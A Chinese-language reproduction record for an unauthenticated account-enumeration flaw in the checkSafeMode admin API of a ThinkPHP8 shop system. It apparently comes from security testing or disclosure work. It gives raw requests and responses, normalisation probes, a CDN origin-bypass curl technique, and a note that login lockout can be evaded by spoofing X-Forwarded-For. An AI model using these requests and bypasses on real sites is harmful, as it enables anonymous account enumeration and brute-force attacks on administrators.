# 后台 checkSafeMode 免鉴权 safe_mode oracle（复现记录）

## 原始请求/响应

请求 1（阳性）：
```
POST /index.php/adminApi/auth/checkSafeMode HTTP/1.1
Host: <MIRROR_HOST>
Content-Type: application/json

{"username":"admin"}
```
```
200 69B
{"code":200,"msg":"success","time":<ts>,"data":{"safe_mode":1}}
```

请求 2（负控）：
```
POST /index.php/adminApi/auth/checkSafeMode HTTP/1.1
Host: <MIRROR_HOST>
Content-Type: application/json

{"username":"zz_notexist_9911"}
```
```
200
{"code":200,"msg":"success","time":<ts>,"data":{"safe_mode":0}}
```

请求 3（归一化行为）：
```
{"username":"Admin"}   -> safe_mode=1
{"username":"ADMIN"}   -> safe_mode=1
{"username":"aDmin"}   -> safe_mode=1
{"username":"admin" + 0..5 空格}  -> safe_mode=1
{"username":" admin"}  -> safe_mode=1
{"username":"admin\t"} / "admin\r\n" / "admin\x0b" / "admin\x00" -> safe_mode=1
{"username":"admin."}  -> safe_mode=0
{"username":"admin"+NBSP / 全角空格 / ZWSP} -> safe_mode=0
{"username":"admin1"}  -> safe_mode=0
```

请求 4（同一时刻的登录锁对照）：
```
POST /index.php/adminApi/auth/login HTTP/1.1
Content-Type: application/json

{"username":"admin","password":"<REDACTED>","safecode":"<REDACTED>"}
```
```
200 92B
{"code":500,"msg":"错误次数太多，请24小时后重试"}
```
=> 登录被 24h 锁挡住，checkSafeMode 仍返回 safe_mode=1，证明该 oracle 与锁/口令校验解耦。

## 判据
- `data.safe_mode == 1`：账号存在且开启二级密码。
- `data.safe_mode == 0`：账号不存在 **或** 存在但未开二级密码（不可区分）。
- 仅凭本端点无法区分上述两种 0，需配合另一条存在性 oracle（如找回密码接口的文案差异）交叉确认。
- 归一化：服务端 trim + 大小写不敏感；不要用空白/大小写变体当不同账号。

## 前置条件
- 目标为鲸商城PRO / 同类 ThinkPHP8 商城，`/index.php/adminApi/` 前缀可达。
- 无需登录态、Cookie、Token、口令、验证码。
- 目标在 CDN/CF 后：`curl --noproxy '*'` + `--resolve <host>:443:<origin_ip>` 直连源站。

## 影响
信息泄露（低危）：后台管理员/客户账号存在性 + 二级密码开启状态可被匿名批量枚举，用于缩小后续口令与 safecode 攻击面；不直接导致登录。

## 关联同类入口
- 商户侧 `/merchantApi/user/checkSafeMode`（同产品同根因，另一路径前缀）。
- `/merchantApi/user/forget` 用户名存在性 oracle（文案二分）。
- 登录失败锁按 X-Forwarded-For 计数 → 随机 XFF 绕过。